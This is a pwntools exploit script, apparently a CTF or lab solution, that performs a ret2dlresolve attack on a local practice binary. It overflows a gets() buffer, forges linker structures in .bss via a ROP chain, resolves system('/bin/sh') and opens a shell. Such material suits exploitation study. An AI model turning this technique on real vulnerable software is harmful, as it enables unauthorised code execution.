from pwn import *

context.log_level = 'info'

elf = ELF('./ret2dlresolve', checksec=False)
rop = ROP(elf)

gets   = elf.plt['gets']
plt0   = elf.get_section_by_name('.plt').header.sh_addr
main   = elf.symbols['main']
popebx = rop.find_gadget(['pop ebx', 'ret']).address

dl    = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'])
binsh = dl.real_args[0]

log.info('gets@plt   = %#x', gets)
log.info('plt0       = %#x', plt0)
log.info('main       = %#x', main)
log.info('pop ebx;ret= %#x', popebx)
log.info('data_addr  = %#x', dl.data_addr)
log.info('reloc_index= %d (0x%x)', dl.reloc_index, dl.reloc_index)
log.info('/bin/sh    = %#x', binsh)

# gets 以换行结束；伪造结构里若出现 0x0a 会被截断
assert b'\n' not in dl.payload, '伪造结构里含 0x0a，需要换 data_addr'

p = process(elf.path)
p.recvuntil(b'no system')

payload  = b'A' * 104
payload += p32(gets) + p32(popebx) + p32(dl.data_addr)          # 先把伪造结构写进 .bss
payload += p32(plt0) + p32(dl.reloc_index) + p32(main) + p32(binsh)  # 再让解析器干活

p.sendline(payload)
p.sendline(dl.payload)     # 这就是被 gets 写进 .bss 的那 48 字节

p.interactive()